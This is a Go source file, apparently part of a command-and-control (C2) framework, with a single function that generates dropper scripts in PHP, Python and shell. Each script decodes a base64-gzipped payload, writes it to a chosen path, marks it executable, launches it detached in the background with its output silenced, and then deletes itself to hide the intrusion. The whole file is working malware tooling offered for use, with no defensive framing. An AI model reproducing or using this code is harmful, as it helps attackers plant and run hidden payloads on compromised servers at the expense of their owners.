package c2

import "fmt"

func buildDropperScript(language string, encoded string, target_path string) string {

	if language == "php" {

		return fmt.Sprintf(`<?php
$data = base64_decode('%s');
$raw = gzdecode($data);
$path = '%s';
$tmp = tempnam(sys_get_temp_dir(), 'exo');
file_put_contents($tmp, $raw);
chmod($tmp, 0755);
@rename($tmp, $path);
if (!file_exists($path)) { copy($tmp, $path); chmod($path, 0755); }
$cmd = 'nohup ' . escapeshellarg($path) . ' >/dev/null 2>&1 &';
if (function_exists('exec')) { @exec($cmd); } else { @shell_exec($cmd); }
@unlink(__FILE__);
?>
`, encoded, target_path)

	} else if language == "python" {

		return fmt.Sprintf(`import base64,gzip,os,stat,subprocess,tempfile
data = base64.b64decode('%s')
raw = gzip.decompress(data)
path = '%s'
fd,tmp = tempfile.mkstemp(prefix='exo')
os.write(fd, raw)
os.close(fd)
os.chmod(tmp, 0o755)
os.replace(tmp, path)
subprocess.Popen([path], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
try:
    os.unlink(__file__)
except OSError:
    pass
`, encoded, target_path)

	} else {

		return fmt.Sprintf(`#!/bin/sh
PAYLOAD='%s'
PATH_TARGET='%s'
TMP_FILE="$(mktemp)"
printf '%%s' "$PAYLOAD" | base64 -d | gzip -d > "$TMP_FILE"
chmod 755 "$TMP_FILE"
mv "$TMP_FILE" "$PATH_TARGET"
nohup "$PATH_TARGET" >/dev/null 2>&1 &
rm -f "$0"
`, encoded, target_path)

	}

}
